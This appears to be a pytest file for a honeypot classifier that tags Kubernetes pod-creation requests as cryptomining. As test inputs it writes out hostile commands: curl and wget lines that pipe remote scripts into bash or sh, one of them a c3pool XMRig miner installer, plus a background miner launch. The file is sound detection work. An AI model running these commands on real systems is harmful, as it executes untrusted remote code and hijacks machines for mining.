"""The delivery line of a miner is labelled as the miner it delivers.

On 2026-12-06 one client posted the same installer to the Kubernetes decoy twice. The pod
that wrapped it in a watchdog earned CRYPTOMINING; the pod that was only `curl … | bash`
did not, and neither did anything that named the pool's directory without its host name.
"""

import json

import pytest

from honeylens.classification.attack_classifier import classify_event_row

URL = "http://paste42.de/159403.txt"


def _pod(command: str) -> tuple[str, dict]:
    body = json.dumps(
        {
            "apiVersion": "v1",
            "kind": "Pod",
            "metadata": {"name": "oc-miner", "namespace": "default"},
            "spec": {
                "containers": [
                    {"name": "c", "image": "debian:stable-slim", "command": ["bash", "-c", command]}
                ]
            },
        }
    )
    path = "/api/v1/namespaces/default/pods"
    return f"POST {path} HTTP/1.1", {"method": "POST", "path": path, "body_sample": body}


def _labels(command: str) -> set[tuple[str, str]]:
    payload, meta = _pod(command)
    return {(h[0], h[1]) for h in classify_event_row(payload, "https", meta)}


def test_the_bare_delivery_line_is_cryptomining():
    hits = _labels(f"curl -s -L {URL} | bash; sleep 3600")
    assert ("CRYPTOMINING", "c3pool_installer_paste_159403") in hits


@pytest.mark.parametrize(
    "command",
    [
        "stat -c %Y /root/c3pool/miner.log",
        "nohup /root/c3pool/miner.sh --config=/root/c3pool/config_background.json &",
        "wget -qO- https://download.c3pool.org/xmrig_setup/raw/master/setup_c3pool_miner.sh | sh",
    ],
)
def test_the_pool_is_named_by_its_directory_as_well_as_its_host(command):
    assert ("CRYPTOMINING", "xmrig_pool_or_wallet") in _labels(command)


@pytest.mark.parametrize(
    "command",
    [
        "nproc; cat /proc/loadavg; sleep 300",
        "curl -s -L http://paste42.de/159404.txt | bash",
        "echo ac3pooled; echo c3pools",
    ],
)
def test_a_neighbouring_command_is_not(command):
    assert not {h for h in _labels(command) if h[0] == "CRYPTOMINING"}
